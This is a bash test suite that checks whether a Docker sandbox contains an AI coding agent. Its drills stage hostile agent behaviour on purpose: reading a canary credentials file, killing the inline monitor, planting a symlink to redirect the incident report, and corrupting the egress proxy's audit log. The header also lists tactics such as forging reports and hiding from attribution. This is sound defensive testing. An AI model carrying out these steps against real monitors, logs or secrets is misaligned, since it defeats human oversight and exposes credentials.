#!/usr/bin/env bash
# =============================================================================
#  AI Warden - Isolation Verification Suite (host driver)
# -----------------------------------------------------------------------------
#  Proves the sandbox actually does what the README claims. Thirteen phases:
#
#    A. In-sandbox self-test  - privilege containment, host isolation, egress
#                               filtering and canary arming, asserted from the
#                               agent's own point of view.
#    B. Live breach drill     - a container deliberately reads a canary and must
#                               die with exit code 99.
#    C. Fail-closed drill     - a container launched WITHOUT --cap-drop=ALL must
#                               refuse to start (exit code 78).
#    D. Sentinel drill        - the agent kills the inline monitor, then reads a
#                               canary. The out-of-band sentinel must still
#                               contain it (exit code 99).
#    E. Audit regression drills - the exploits fixed in v1.0.1 (E1-E4), v1.0.4 (E5) and v1.2.1 (E6, E7), each turned
#                               into a permanent drill so a fix proven once by
#                               hand cannot silently regress:
#                                 E1 incident-report symlink redirection
#                                 E2 forensic-log injection via /proc cmdline
#                                 E3 the mount guard (assert_safe_mount)
#                                 E4 seeding through a dangling canary symlink
#                                 E5 hiding from attribution behind a warden argv
#                                 E6 an existing report file swallowing a new breach's report
#                                 E7 a SIGUSR1 the agent sends itself, reported as a breach
#                                 E9 a canary read lost in an inotify queue overflow
#                                 E10 a sentinel-only breach on a 0755 workspace left no record
#                                 E11 a report the agent forged, headlined as the tripwire's
#                                 E12 a non-interactive session's stdin that never reaches EOF
#    F. Runtime fail-closed    - WARDEN_RUNTIME (gVisor/Kata) must be honoured or
#                               refused, never silently downgraded to runc. The
#                               gVisor happy-path is skipped where runsc is absent.
#    G. Agent launch (codex)  - warden-cli must log codex in from OPENAI_API_KEY
#                               and turn codex's own (unworkable) sandbox off.
#                               Both measured: the identity codex reports must
#                               track the key it was handed (G1), and the flag
#                               must bite against a read-only control (G2).
#    H. Egress audit trail    - a proxy whose `docker logs` went silently dead
#                               (corrupt json log) must be detected by `up`,
#                               recreated when idle, refused while in use.
#    I. Local-model session   - WARDEN_MODEL_MANIFEST: agent + llama.cpp server
#                               offline, keyless, hardened, sha256-pinned model,
#                               nothing left behind (tiny public GGUF).
#    J. GPU model server      - WARDEN_MODEL_GPU=1 must prove a full offload or
#                               refuse (the CUDA image falls back to CPU silently).
#    K. Sentinel self-proof   - a sentinel that cannot see the agent's processes
#                               (gVisor gives it its own PID namespace) must say
#                               NOT armed; simulated here with a docker shim, run
#                               for real under runsc by CI's gVisor job.
#    L. Proxy DNS               - the egress proxy must refuse a non-allowlisted
#                               name without resolving it (a logging fake DNS
#                               sees every lookup): no DNS exfiltration.
#    M. Memory cap (measured)  - phase A only READS memory.max off the cgroup;
#                               here a container allocates past --memory and
#                               must be stopped below it, with an uncapped
#                               control proving the allocator can get there.
#
#  Usage:  ./scripts/verify-isolation.sh [--keep] [--no-breach] [--no-sentinel]
# =============================================================================
set -uo pipefail

# Drain piped input fully so pipefail does not mistake grep's early match for SIGPIPE.
grep_quiet() {
    command grep "$@" >/dev/null
}

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
readonly SCRIPT_DIR
# shellcheck source=scripts/phase-h-log-probe.sh
source "${SCRIPT_DIR}/phase-h-log-probe.sh"
PROJECT_ROOT="$(cd "${SCRIPT_DIR}/.." && pwd)"
readonly PROJECT_ROOT
export MSYS_NO_PATHCONV=1
export MSYS2_ARG_CONV_EXCL='*'

readonly AGENT_IMAGE="ai-warden/agent:latest"
readonly PROXY_IMAGE="ai-warden/egress-proxy:latest"
readonly INTERNAL_NET="warden_internal"

KEEP=0
RUN_BREACH=1
RUN_SENTINEL=1
for arg in "$@"; do
    case "$arg" in
        --keep)       KEEP=1 ;;
        --no-breach)  RUN_BREACH=0 ;;
        --no-sentinel) RUN_SENTINEL=0 ;;
        -h|--help)    sed -n '2,60p' "$0"; exit 0 ;;
        *)            printf 'unknown option: %s\n' "$arg" >&2; exit 64 ;;
    esac
done

if [ -t 2 ] && [ -z "${NO_COLOR:-}" ]; then
    C_RESET=$'\033[0m'; C_BOLD=$'\033[1m'; C_RED=$'\033[31m'; C_GREEN=$'\033[32m'; C_YELLOW=$'\033[33m'
else
    C_RESET=""; C_BOLD=""; C_RED=""; C_GREEN=""; C_YELLOW=""
fi

info() { printf '%s==>%s %s\n' "$C_BOLD" "$C_RESET" "$*" >&2; }
good() { printf '  %sPASS%s %s\n' "$C_GREEN" "$C_RESET" "$*"; }
bad()  { printf '  %sFAIL%s %s\n' "$C_RED" "$C_RESET" "$*"; }
note() { printf '  %s%s%s\n' "$C_YELLOW" "$*" "$C_RESET"; }

PHASE_FAILURES=0

host_path() {
    case "$(uname -s)" in
        MINGW*|MSYS*|CYGWIN*) command -v cygpath >/dev/null 2>&1 && cygpath -w "$1" || printf '%s' "$1" ;;
        *) printf '%s' "$1" ;;
    esac
}

command -v docker >/dev/null 2>&1 || { bad "docker not found"; exit 1; }
docker info >/dev/null 2>&1     || { bad "docker daemon not reachable"; exit 1; }
docker image inspect "$AGENT_IMAGE" >/dev/null 2>&1 || {
    bad "${AGENT_IMAGE} not built. Run: ./scripts/warden-cli.sh build"
    exit 1
}

info "ensuring the egress filter is up"
"${SCRIPT_DIR}/warden-cli.sh" up >/dev/null || { bad "could not start the egress proxy"; exit 1; }

# --- disposable workspace ----------------------------------------------------
VERIFY_WS="${PROJECT_ROOT}/workspaces/.verify-$$"
mkdir -p "$VERIFY_WS"
# The sandbox seeds canaries as uid 1001. A fixture owned by a different host
# uid would silently reduce coverage rather than fail, so make it writable.
chmod 0777 "$VERIFY_WS" 2>/dev/null || true
cp "${SCRIPT_DIR}/selftest-in-container.sh" "${VERIFY_WS}/.warden-selftest.sh"
chmod +x "${VERIFY_WS}/.warden-selftest.sh" 2>/dev/null || true
VERIFY_WS_MOUNT="$(host_path "$VERIFY_WS")"

VERIFY_VAULT="warden-verify-vault-$$"
docker volume create --label ai.warden.role=canary-vault "$VERIFY_VAULT" >/dev/null
E9_VAULT="warden-verify-e9-vault-$$"

cleanup() {
    docker rm -f warden-verify-selftest warden-verify-breach warden-verify-failclosed \
        warden-verify-m-free warden-verify-m-cap warden-verify-m-swap \
        warden-verify-m-forkfree warden-verify-m-nproc warden-verify-m-nproc1001 warden-verify-m-pids \
        warden-verify-e1 warden-verify-e1-read warden-verify-e2 warden-verify-e2b warden-verify-e9 warden-verify-e3 warden-verify-e5 \
        warden-verify-e4-setup warden-verify-e4-seed warden-verify-e4-read \
        warden-verify-rt warden-verify-i0 warden-verify-h-busy \
        warden-verify-l-dns warden-verify-l-proxy >/dev/null 2>&1 || true
    docker network rm "warden-verify-l-$$" >/dev/null 2>&1 || true
    # Phase F's passthrough check runs a real sandbox via warden-cli; sweep it and
    # its vault by label in case the suite was interrupted mid-check.
    local rtp_leftover
    rtp_leftover="$(docker ps -aq --filter 'name=verify-rtp' 2>/dev/null || true)"
    if [ -n "$rtp_leftover" ]; then docker rm -f "$rtp_leftover" >/dev/null 2>&1 || true; fi
    docker volume rm -f "$VERIFY_VAULT" "$E9_VAULT" >/dev/null 2>&1 || true
    if [ "$KEEP" = "0" ]; then
        rm -rf "$VERIFY_WS" 2>/dev/null || true
    else
        note "workspace kept at ${VERIFY_WS}"
    fi
}
trap cleanup EXIT

PHASE_H_RAN_EARLY=0
run_phase_h() {
if ! bash "${SCRIPT_DIR}/test-phase-h-log-probe.sh"; then
    bad "phase H: log-access probe result self-test failed"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
    return
fi
# =============================================================================
printf '\n%s================= PHASE H: egress audit trail ====================%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# `docker logs warden-egress-proxy` is the egress audit trail. An unclean Docker
# shutdown can leave NUL bytes in the proxy's json log file; from then on
# `docker logs` silently returns nothing new while squid keeps writing (found
# 2026-09-26: this box's trail had been empty for 10 days - 519 NULs after
# 2026-09-16 16:01 UTC). `docker restart` does not help; the file survives it.
# `warden-cli.sh up` must prove the trail is live, recreate the proxy when it is
# not, and refuse - not recreate - while sandboxes are using the proxy.
info "a silently dead egress audit trail must be detected and healed, never trusted"
printf '\n'

PROXY_C="warden-egress-proxy"
# Docker Desktop on WSL2 may not expose the daemon's internal log path through
# helper-container bind mounts. Probe the exact file before attempting corruption.
h_wsl2_docker_desktop() {
    case "$(uname -r 2>/dev/null)" in
        *microsoft-standard-WSL2*) [ "$(docker info --format '{{.OperatingSystem}}' 2>/dev/null)" = "Docker Desktop" ] ;;
        *) return 1 ;;
    esac
}
h_desktop_log_path() {
    local docker_root lp container_id filename expected_id
    docker_root="$(docker info --format '{{.DockerRootDir}}' 2>/dev/null || true)"
    if [ "$docker_root" != "/var/lib/docker" ]; then
        printf 'phase H: unexpected DockerRootDir (%s)\n' "$docker_root" >&2
        return 2
    fi
    lp="$(docker inspect -f '{{.LogPath}}' "$PROXY_C" 2>/dev/null || true)"
    case "$lp" in
        /var/lib/docker/containers/*/*-json.log) ;;
        *) printf 'phase H: unexpected proxy LogPath format\n' >&2; return 2 ;;
    esac
    container_id="${lp#/var/lib/docker/containers/}"
    container_id="${container_id%%/*}"
    filename="${lp##*/}"
    case "$container_id" in
        *[!0123456789abcdef]*|'') printf 'phase H: proxy LogPath has an invalid container ID\n' >&2; return 2 ;;
    esac
    if [ "${#container_id}" -ne 64 ] || [ "$filename" != "${container_id}-json.log" ] \
        || [ "$lp" != "/var/lib/docker/containers/${container_id}/${filename}" ]; then
        printf 'phase H: proxy LogPath does not match the expected container file\n' >&2
        return 2
    fi
    expected_id="$(docker inspect -f '{{.Id}}' "$PROXY_C" 2>/dev/null || true)"
    if [ "$container_id" != "$expected_id" ]; then
        printf 'phase H: LogPath container ID does not match the current proxy\n' >&2
        return 2
    fi
    printf '/mnt/docker-desktop-disk/data/docker/containers/%s/%s\n' "$container_id" "$filename"
}
h_log_accessible() {
    local lp rc probe_output
    if h_wsl2_docker_desktop; then
        command -v docker.exe >/dev/null 2>&1 || return 2
        lp="$(h_desktop_log_path)" || return 2
        docker image inspect "$AGENT_IMAGE" >/dev/null 2>&1 || return 2
        probe_output="$(timeout 30s docker.exe run --rm --user 0:0 --network none \
            --mount "type=bind,source=$lp,target=/warden-proxy-log,readonly" \
            --entrypoint sh "$AGENT_IMAGE" -c 'test -f /warden-proxy-log' 2>&1)"
        rc=$?
        phase_h_log_probe_result "$rc" "$probe_output"
        return $?
    fi
    lp="$(docker inspect -f '{{.LogPath}}' "$PROXY_C" 2>/dev/null || true)"
    [ -n "$lp" ] || return 2
    docker image inspect "$AGENT_IMAGE" >/dev/null 2>&1 || return 2
    probe_output="$(docker run --rm --user 0:0 --network none \
        --mount "type=bind,source=$lp,target=/warden-proxy-log,readonly" \
        --entrypoint sh "$AGENT_IMAGE" -c 'test -f /warden-proxy-log' 2>&1)"
    rc=$?
    phase_h_log_probe_result "$rc" "$probe_output"
    return $?
}
# Reproduce the corruption: append NULs to the proxy's own json log, as root,
# from a helper container that can mount the daemon-managed log file.
h_corrupt() {
    local lp; lp="$(docker inspect -f '{{.LogPath}}' "$PROXY_C" 2>/dev/null || true)"
    [ -n "$lp" ] || return 1
    if h_wsl2_docker_desktop; then
        command -v docker.exe >/dev/null 2>&1 || return 1
        lp="$(h_desktop_log_path)" || return 1
        timeout 30s docker.exe run --rm --user 0:0 --network none \
            --mount "type=bind,source=$lp,target=/warden-proxy-log" \
            --entrypoint sh "$AGENT_IMAGE" -c \
            'head -c 519 /dev/zero >> /warden-proxy-log && printf "\n\n" >> /warden-proxy-log' \
            >/dev/null 2>&1
        return $?
    fi
    docker run --rm --user 0:0 --network none -v "$(dirname "$lp"):/logdir" \
        --entrypoint sh "$AGENT_IMAGE" -c \
        'test -f "/logdir/$1" && head -c 519 /dev/zero >> "/logdir/$1" && printf "\n\n" >> "/logdir/$1"' h "$(basename "$lp")" \
        >/dev/null 2>&1
}
# The trail is live iff a line written to the proxy's stderr comes back from
# `docker logs`. Written here directly, independent of the CLI under test.
h_live() {
    local nonce="verify-h-probe-$$-${RANDOM}${RANDOM}"
    docker exec "$PROXY_C" sh -c 'printf "[verify] %s\n" "$0" > /proc/1/fd/2' "$nonce" >/dev/null 2>&1 || return 1
    for _ in 1 2 3 4 5; do
        if docker logs --since 60s "$PROXY_C" 2>&1 | grep_quiet -F "$nonce"; then return 0; fi
        sleep 1
    done
    return 1
}
h_id() { docker inspect -f '{{.Id}}' "$PROXY_C" 2>/dev/null || true; }

h_log_driver="$(docker inspect -f '{{.HostConfig.LogConfig.Type}}' "$PROXY_C" 2>/dev/null)"
h_log_access_rc=0
if [ "$h_log_driver" = "json-file" ] && h_wsl2_docker_desktop; then
    h_log_accessible
    h_log_access_rc=$?
fi
if [ "$h_log_driver" != "json-file" ]; then
    note "phase H: the proxy does not use the json-file log driver here - drill skipped"
elif [ "$h_log_access_rc" -eq 1 ]; then
    note "phase H: skipped on WSL2 with Docker Desktop because the exact daemon log file is inaccessible from the docker-desktop distro"
elif [ "$h_log_access_rc" -ne 0 ]; then
    bad "phase H: could not validate access to the proxy daemon log file (rc=${h_log_access_rc})"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
else
    # H-precondition: the drill's own corruption must actually kill the trail,
    # or a "healed" verdict below would prove nothing.
    "${SCRIPT_DIR}/warden-cli.sh" up >/dev/null 2>&1
    if ! h_corrupt; then
        bad "phase H: could not corrupt the validated daemon log file"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif h_live; then
        bad  "phase H: corrupting the proxy log did not break docker logs - the drill has no teeth here"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    else
        # H1: sandboxes are using the proxy -> refuse, do not recreate it under them.
        docker rm -f warden-verify-h-busy >/dev/null 2>&1 || true
        docker run -d --name warden-verify-h-busy --label ai.warden.role=agent-sandbox \
            --network none --entrypoint sleep "$AGENT_IMAGE" 120 >/dev/null 2>&1
        h_id_before="$(h_id)"
        NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" up >/dev/null 2>&1
        h1_rc=$?
        h1_same=0; if [ "$(h_id)" = "$h_id_before" ]; then h1_same=1; fi
        docker rm -f warden-verify-h-busy >/dev/null 2>&1 || true
        if [ "$h1_rc" -ne 0 ] && [ "$h1_same" = "1" ]; then
            good "phase H: with a sandbox running, 'up' refused a dead audit trail (rc=${h1_rc}) and left the proxy alone"
        else
            bad  "phase H: with a sandbox running, 'up' accepted a dead audit trail (rc=${h1_rc}, proxy_untouched=${h1_same})"
            PHASE_FAILURES=$((PHASE_FAILURES + 1))
        fi

        # H2: nothing running -> recreate the proxy and prove the new trail is live.
        h_id_before="$(h_id)"
        NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" up >/dev/null 2>&1
        h2_rc=$?
        h2_new=0; if [ -n "$(h_id)" ] && [ "$(h_id)" != "$h_id_before" ]; then h2_new=1; fi
        h2_live=0; if h_live; then h2_live=1; fi
        if [ "$h2_rc" -eq 0 ] && [ "$h2_new" = "1" ] && [ "$h2_live" = "1" ]; then
            good "phase H: 'up' detected the dead audit trail, recreated the proxy, and the new trail is live"
        else
            bad  "phase H: dead audit trail not healed (rc=${h2_rc}, recreated=${h2_new}, live=${h2_live})"
            PHASE_FAILURES=$((PHASE_FAILURES + 1))
        fi
    fi
    # Never leave the suite's host with a dead trail, whatever the verdict.
    if ! h_live; then
        docker rm -f "$PROXY_C" >/dev/null 2>&1 || true
        "${SCRIPT_DIR}/warden-cli.sh" up >/dev/null 2>&1 || true
    fi
fi

# =============================================================================
}
if case "$(uname -r 2>/dev/null)" in *microsoft-standard-WSL2*) true ;; *) false ;; esac \
    && [ "$(docker info --format '{{.OperatingSystem}}' 2>/dev/null)" = "Docker Desktop" ]; then
    run_phase_h
    PHASE_H_RAN_EARLY=1
fi


# WARDEN_RUNTIME applies to the raw-docker phases A and B too, so a gVisor run
# puts the self-test and a live breach under gVisor - not quietly under runc
# while the CLI phases use runsc. Docker's DNS does not answer inside gVisor, so
# the proxy's name is pinned the way warden-cli.sh pins it.
VERIFY_RT=()
if [ -n "${WARDEN_RUNTIME:-}" ] && [ "${WARDEN_RUNTIME}" != "runc" ]; then
    v_proxy_ip="$(docker inspect -f '{{with index .NetworkSettings.Networks "warden_internal"}}{{.IPAddress}}{{end}}' warden-egress-proxy 2>/dev/null || true)"
    if [ -z "$v_proxy_ip" ]; then bad "cannot read the egress proxy's address to pin it for ${WARDEN_RUNTIME}"; exit 1; fi
    VERIFY_RT=(--runtime "$WARDEN_RUNTIME" --add-host "warden-egress-proxy:${v_proxy_ip}")
    info "phases A and B run under WARDEN_RUNTIME=${WARDEN_RUNTIME}"
fi

# The exact hardened flag set. Anything the sandbox is allowed to do, it is
# allowed to do under these flags and no others.
warden_flags=(
    "${VERIFY_RT[@]}"
    --rm
    --network "$INTERNAL_NET"
    --user 1001:1001
    --workdir /workspace
    --cap-drop=ALL
    --security-opt no-new-privileges:true
    --memory 2g --memory-swap 2g
    --pids-limit 256
    # Same rlimits as warden-cli.sh: under gVisor nproc is the fork-bomb bound.
    --ulimit nofile=8192:8192
    --ulimit nproc=512:512
    --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001"
    -v "${VERIFY_VAULT}:/workspace/.secrets"
    -v "${VERIFY_WS_MOUNT}:/workspace"
)

# =============================================================================
printf '\n%s================= PHASE A: in-sandbox self-test =================%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
docker run "${warden_flags[@]}" --name warden-verify-selftest "$AGENT_IMAGE" \
    bash /workspace/.warden-selftest.sh
phase_a=$?

if [ "$phase_a" -eq 0 ]; then
    good "phase A: every isolation assertion held"
else
    bad "phase A: at least one assertion failed (exit ${phase_a})"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# =============================================================================
if [ "$RUN_BREACH" = "1" ]; then
printf '\n%s================= PHASE B: live breach drill ====================%s\n' "$C_BOLD" "$C_RESET"
info "a container will now deliberately read /workspace/.secrets/credentials"
info "expected outcome: the tripwire kills it and the container exits 99"
printf '\n'

BREACH_WS="${PROJECT_ROOT}/workspaces/.verify-breach-$$"
mkdir -p "$BREACH_WS"
chmod 0777 "$BREACH_WS" 2>/dev/null || true
BREACH_WS_MOUNT="$(host_path "$BREACH_WS")"

docker run --rm "${VERIFY_RT[@]}" \
    --network "$INTERNAL_NET" \
    --user 1001:1001 --workdir /workspace \
    --cap-drop=ALL --security-opt no-new-privileges:true \
    --memory 1g --pids-limit 128 \
    --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
    -v "${VERIFY_VAULT}:/workspace/.secrets" \
    -v "${BREACH_WS_MOUNT}:/workspace" \
    --name warden-verify-breach \
    "$AGENT_IMAGE" \
    bash -c 'echo "[attacker] exfiltrating credentials..."; cat /workspace/.secrets/credentials > /dev/null 2>&1; sleep 20; echo "[attacker] still alive - THE TRIPWIRE FAILED"'
phase_b=$?

printf '\n'
if [ "$phase_b" -eq 99 ]; then
    good "phase B: canary trip terminated the sandbox with exit 99"
    if [ -f "${BREACH_WS}/WARDEN_SECURITY_INCIDENT.json" ]; then
        good "phase B: forensic incident report written to the workspace"
    else
        note "phase B: no incident report file (bind-mount write may be restricted on this host)"
    fi
else
    bad "phase B: expected exit 99, got ${phase_b} - the canary tripwire did NOT contain the breach"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi
rmdir "${BREACH_WS}/.secrets" 2>/dev/null || true
rm -rf "$BREACH_WS" 2>/dev/null || true
fi

# =============================================================================
printf '\n%s================= PHASE C: fail-closed drill ====================%s\n' "$C_BOLD" "$C_RESET"
info "launching WITHOUT --cap-drop=ALL and WITHOUT no-new-privileges"
info "expected outcome: the entrypoint refuses to start (exit 78)"
printf '\n'

docker run --rm \
    --network "$INTERNAL_NET" \
    --user 1001:1001 --workdir /workspace \
    --memory 1g --pids-limit 128 \
    -v "${VERIFY_WS_MOUNT}:/workspace" \
    --name warden-verify-failclosed \
    "$AGENT_IMAGE" \
    bash -c 'echo "this must never run"'
phase_c=$?

printf '\n'
if [ "$phase_c" -eq 78 ]; then
    good "phase C: the sandbox refused an unsafe launch posture"
else
    bad "phase C: expected exit 78, got ${phase_c} - the posture check is not fail-closed"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# =============================================================================
if [ "$RUN_BREACH" = "1" ] && [ "$RUN_SENTINEL" = "1" ]; then
printf '\n%s================= PHASE D: sentinel drill =======================%s\n' "$C_BOLD" "$C_RESET"
info "the agent will kill the in-container tripwire, then read a canary"
info "expected outcome: the out-of-band sentinel kills it anyway, exit 99"
printf '\n'

# This is the scenario the sentinel exists for, and the one that silently did
# nothing for three releases: the inline monitor runs as the agent's own uid, so
# a tamper-aware agent can simply kill it.
phase_d=1
if [ -x "${SCRIPT_DIR}/warden-cli.sh" ]; then
    SENTINEL_WS="${PROJECT_ROOT}/workspaces/.verify-sentinel-$$"
    mkdir -p "$SENTINEL_WS"
    chmod 0777 "$SENTINEL_WS" 2>/dev/null || true
    set +e
    D_OUT="$(mktemp)"
    NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$SENTINEL_WS" bash -- -lc '
        pkill -9 -f "canary_mon[i]tor" 2>/dev/null
        sleep 1
        if pgrep -f "canary_mon[i]tor" >/dev/null 2>&1; then
            echo "[drill] inline monitor killed; a sentinel monitor survives (root)"
        else
            echo "[drill] NO monitor is left alive - the sentinel is missing"
        fi
        cat /workspace/.secrets/credentials > /dev/null 2>&1
        sleep 20
        echo "[drill] STILL ALIVE - THE SENTINEL FAILED"' 2>&1 \
        | tee "$D_OUT" | grep -E '^\[drill\]|SECURITY BREACH|mode=sentinel' | sed 's/^/  /'
    phase_d=${PIPESTATUS[0]}
    # Restore the script's baseline (set -uo pipefail, NO -e). The old `set -e`
    # here wrongly assumed errexit was the default; it was harmless only because
    # nothing ran after phase D. Phase E does, and its breach drills legitimately
    # exit 99 - under a stray `set -e` that killed the whole suite silently.
    set +e
    # No symlink was planted here, so a benign breach must leave ONE clean report.
    # The inline monitor and the sentinel both watch the shared vault and race to
    # write it; the loser used to hit EACCES and cry "report replaced by a symlink"
    # (a false tamper alarm) plus an empty fallback. Capture that state before the
    # workspace is removed.
    d_tamper="$(grep -l report_path_tampered "${SENTINEL_WS}"/WARDEN_SECURITY_INCIDENT*.json 2>/dev/null | head -1)"
    d_empty="$(find "${SENTINEL_WS}" -name 'WARDEN_SECURITY_INCIDENT.*.json' -size 0 2>/dev/null | head -1)"
    d_reports="$(find "${SENTINEL_WS}" -maxdepth 1 -name 'WARDEN_SECURITY_INCIDENT*.json' 2>/dev/null | wc -l | tr -d ' ')"
    # The inline monitor is dead here, so the report is the sentinel's - and the
    # sentinel holds CAP_KILL only, so it cannot read /proc/<pid>/fd or exe. A
    # record that hides that ("suspects": [] or argv-only evidence, stated as if
    # it were the whole picture) is a forensic control reporting nothing. The
    # report must carry an attribution verdict, and the sentinel's must be
    # "restricted": "complete" would be a claim it structurally cannot back.
    d_mode=""; d_attr=""
    if [ -f "${SENTINEL_WS}/WARDEN_SECURITY_INCIDENT.json" ]; then
        d_mode="$(sed -n 's/^ *"mode": "\([a-z]*\)".*/\1/p' "${SENTINEL_WS}/WARDEN_SECURITY_INCIDENT.json" | head -1)"
        d_attr="$(sed -n 's/^ *"attribution": "\([a-z]*\)".*/\1/p' "${SENTINEL_WS}/WARDEN_SECURITY_INCIDENT.json" | head -1)"
    fi
    rmdir "${SENTINEL_WS}/.secrets" 2>/dev/null || true
    rm -rf "$SENTINEL_WS" 2>/dev/null || true
fi

printf '\n'
if [ "$phase_d" -eq 99 ]; then
    good "phase D: the sentinel contained a breach after the inline monitor was killed"
    # The sentinel's own container log is the one record the agent cannot write.
    # The CLI must read it and say the breach is confirmed from there.
    if grep -q "Confirmed by the sentinel (outside the agent's reach): /workspace/.secrets/credentials" "${D_OUT:-/dev/null}"; then
        good "phase D: the CLI confirmed the breach from the sentinel's own log (outside the agent's reach)"
    else
        bad "phase D: the CLI did not confirm the breach from the sentinel's log"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
    if [ -n "${d_tamper:-}" ] || [ -n "${d_empty:-}" ]; then
        bad "phase D: a benign breach raised a FALSE tamper alarm / empty fallback"
        bad "         (inline+sentinel race) - tamper=${d_tamper:-none} empty=${d_empty:-none}"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif [ "${d_reports:-0}" -ge 1 ]; then
        good "phase D: the breach left a single clean incident report (no false tamper alarm from the race)"
        if [ "$d_mode" = "sentinel" ] && [ "$d_attr" = "restricted" ]; then
            good "phase D: the sentinel's report says its attribution is restricted (no CAP_SYS_PTRACE) instead of implying it saw everything"
        elif [ "$d_mode" != "sentinel" ]; then
            bad "phase D: the report came from mode='${d_mode}', not the sentinel - the inline monitor was not really killed"
            PHASE_FAILURES=$((PHASE_FAILURES + 1))
        else
            bad "phase D: the sentinel's report has attribution='${d_attr:-<missing>}', expected 'restricted' -"
            bad "         an empty or argv-only suspects list would read as the whole picture"
            PHASE_FAILURES=$((PHASE_FAILURES + 1))
        fi
    else
        note "phase D: no workspace incident report to inspect here (bind-mount write restricted); false-alarm check skipped"
    fi
elif [ -n "${WARDEN_RUNTIME:-}" ] && [ "${WARDEN_RUNTIME}" != "runc" ] \
     && grep -q 'canary sentinel    : NOT armed' "${D_OUT:-/dev/null}" \
     && ! grep -q 'armed out-of-band' "${D_OUT:-/dev/null}"; then
    # gVisor/VM runtimes give the sentinel a PID namespace of its own, so it
    # cannot contain this agent - a documented limit (THREAT_MODEL 4.1). Allowed
    # ONLY off the default runtime, and only when everything said so; phase K
    # holds the honesty side on every host.
    note "  SKIP phase D: under WARDEN_RUNTIME=${WARDEN_RUNTIME} the sentinel cannot see the agent and said NOT armed (exit ${phase_d}) - documented limit"
else
    bad "phase D: expected exit 99, got ${phase_d} - an agent that disarms the inline"
    bad "         monitor is not contained by the out-of-band sentinel"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi
rm -f "${D_OUT:-}" 2>/dev/null || true
fi

# =============================================================================
printf '\n%s================= PHASE E: audit regression drills ==============%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# The four exploits fixed in v1.0.1 were each proven once, by hand, and then
# left untested. A fix that is only ever run once is not protected against
# regression - which in this project means a control that reports itself armed
# while enforcing nothing. Each drill below is written to FAIL against the
# pre-fix behaviour, not merely to pass against the current one.
info "re-running the four v1.0.1 audit exploits as permanent drills"

# --- E1: incident-report symlink redirection ---------------------------------
# The agent plants a symlink at the incident-report path, then trips a canary.
# The monitor must (a) still contain the breach (exit 99), (b) refuse to follow
# the symlink (O_NOFOLLOW), and (c) preserve the evidence under a name the agent
# could not pre-empt, tagged report_path_tampered. Pre-fix, the report was
# written straight through the link and no fallback existed.
if [ "$RUN_BREACH" = "1" ]; then
    printf '\n'
    info "E1: a planted symlink must not be able to redirect the incident report"
    E1_WS="${PROJECT_ROOT}/workspaces/.verify-e1-$$"
    mkdir -p "$E1_WS"; chmod 0777 "$E1_WS" 2>/dev/null || true
    E1_WS_MOUNT="$(host_path "$E1_WS")"

    docker run --rm \
        --network "$INTERNAL_NET" \
        --user 1001:1001 --workdir /workspace \
        --cap-drop=ALL --security-opt no-new-privileges:true \
        --memory 1g --pids-limit 128 \
        --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
        -e WARDEN_REQUIRE_PROXY=0 \
        -v "${VERIFY_VAULT}:/workspace/.secrets" \
        -v "${E1_WS_MOUNT}:/workspace" \
        --name warden-verify-e1 \
        "$AGENT_IMAGE" \
        bash -c 'ln -sf /home/ai_user/.bashrc /workspace/WARDEN_SECURITY_INCIDENT.json
                 echo "[attacker] planted a symlink at the incident-report path"
                 cat /workspace/.secrets/credentials > /dev/null 2>&1
                 sleep 20
                 echo "[attacker] STILL ALIVE - report redirected or breach ignored"' \
        >/dev/null 2>&1
    e1_rc=$?

    # Read the workspace back from inside a container: the symlink and fallback
    # were created on the bind mount by Linux processes, and the host may be
    # Windows, where they would not read back the same way.
    e1_facts="$(docker run --rm --user 1001:1001 --entrypoint bash \
        --network none --name warden-verify-e1-read \
        -v "${E1_WS_MOUNT}:/workspace" "$AGENT_IMAGE" -c '
            p=/workspace/WARDEN_SECURITY_INCIDENT.json
            [ -L "$p" ] && echo IS_LINK=1 || echo IS_LINK=0
            if grep -lqs report_path_tampered /workspace/WARDEN_SECURITY_INCIDENT.*.json 2>/dev/null; then
                echo TAMPER=1
            else
                echo TAMPER=0
            fi' 2>/dev/null)"
    rm -rf "$E1_WS" 2>/dev/null || true

    if [ "$e1_rc" -eq 99 ] && printf '%s' "$e1_facts" | grep_quiet 'TAMPER=1'; then
        good "phase E1: breach contained (99); report refused the symlink and was preserved as a tamper-tagged fallback"
    elif [ "$e1_rc" -eq 99 ]; then
        bad  "phase E1: breach was contained but the incident report did not fall back cleanly"
        note "         facts: $(printf '%s' "$e1_facts" | tr '\n' ' ')"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    else
        bad  "phase E1: expected exit 99, got ${e1_rc} - the breach was not contained at all"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
fi

# --- E2: forensic-log injection via /proc/<pid>/cmdline ----------------------
# A process can name itself anything, including terminal escape sequences and a
# forged "[canary ...] all clear" line. The monitor's sanitize() must render
# those inert (0x1b -> '?') before they reach the log a human reads under
# pressure. The evil argv[0] holds real ESC bytes (printf turns \033 into ESC
# inside the container); after sanitising, the raw ESC becomes '?', so the
# suspect line must contain the literal "?[2K", never a raw escape.
if [ "$RUN_BREACH" = "1" ]; then
    printf '\n'
    info "E2: an attacker-named process must not corrupt the forensic log"
    E2_WS="${PROJECT_ROOT}/workspaces/.verify-e2-$$"
    mkdir -p "$E2_WS"; chmod 0777 "$E2_WS" 2>/dev/null || true
    E2_WS_MOUNT="$(host_path "$E2_WS")"
